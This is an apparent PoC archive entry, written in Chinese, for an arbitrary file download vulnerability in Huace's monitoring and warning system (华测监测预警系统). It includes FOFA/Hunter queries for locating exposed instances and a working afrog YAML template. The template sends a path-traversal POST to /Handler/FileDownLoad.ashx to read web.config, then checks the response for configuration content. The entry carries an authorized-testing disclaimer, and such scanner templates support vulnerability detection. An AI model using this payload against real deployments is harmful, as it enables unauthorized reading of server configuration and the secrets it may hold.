---
title: 'huace-handler-filedownload: 华测监测预警系统任意文件下载'
cve: ''
severity: 高危
type: ''
vendor: ''
product: huace
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huace-handler-filedownload.yaml
biupoc_url: https://poc.biu.life/ti/EN5YKjtmI9jeTuq5H9Qm4s8igkdu_0z5fRJGsFquXe7a7-GbewTBkYNHmhtr-1bW2hFGb53RkO1IFhTu4W2yW2pUUTGSzzPZMuxj7qdZD-BV4erXrTR-_PuIdnYBoHejtw
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9FFileDownLoad.ashx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/hackzkaq/article/details/133923362
- https://cn-sec.com/archives/2115590.html
- https://github.com/SleepingBag945/dddd/releases
- https://cn-sec.com/archives/2108373.html
- https://github.com/jinghu11/Kpanda-vulnerability/blob/main/H5-2%E5%8D%8E%E6%B5%8B-%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.pdf
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# huace-handler-filedownload: 华测监测预警系统任意文件下载

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EN5YKjtmI9jeTuq5H9Qm4s8igkdu_0z5fRJGsFquXe7a7-GbewTBkYNHmhtr-1bW2hFGb53RkO1IFhTu4W2yW2pUUTGSzzPZMuxj7qdZD-BV4erXrTR-_PuIdnYBoHejtw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：huace
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

上海华测导航技术股份有限公司的华测监测预警系统可下载任意文件，如web.config文件等。fofa: app="华测监测预警系统2.2"hunter: app.name="华测监测预警系统"

## PoC

```yaml
id: huace-handler-filedownload

info:
  name: 华测监测预警系统任意文件下载
  author: hufei
  severity: high
  verified: true
  description: |-
    上海华测导航技术股份有限公司的华测监测预警系统可下载任意文件，如web.config文件等。
    fofa: app="华测监测预警系统2.2"
    hunter: app.name="华测监测预警系统"
  tags: huace,filedownload
  created: 2023/09/21

rules:
  r0:
    request:
      method: POST
      path: /Handler/FileDownLoad.ashx
      body: filename=1&filepath=..%2F..%2Fweb.config
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'configuration') &&
      response.body.bcontains(b'appSettings') &&
      response.body.bcontains(b'SkinId') &&
      response.body.bcontains(b'AppId') &&
      response.body.bcontains(b'SysName') &&
      response.body.bcontains(b'SysNameEn')
expression: r0()
```

独立文件：[`pocs/2025/2025_huace-handler-filedownload-华测监测预警系统任意文件下载.yaml`](../../pocs/2025/2025_huace-handler-filedownload-华测监测预警系统任意文件下载.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huace-handler-filedownload.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9FFileDownLoad.ashx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/hackzkaq/article/details/133923362
- https://cn-sec.com/archives/2115590.html
- https://github.com/SleepingBag945/dddd/releases
- https://cn-sec.com/archives/2108373.html
- https://github.com/jinghu11/Kpanda-vulnerability/blob/main/H5-2%E5%8D%8E%E6%B5%8B-%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.pdf
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
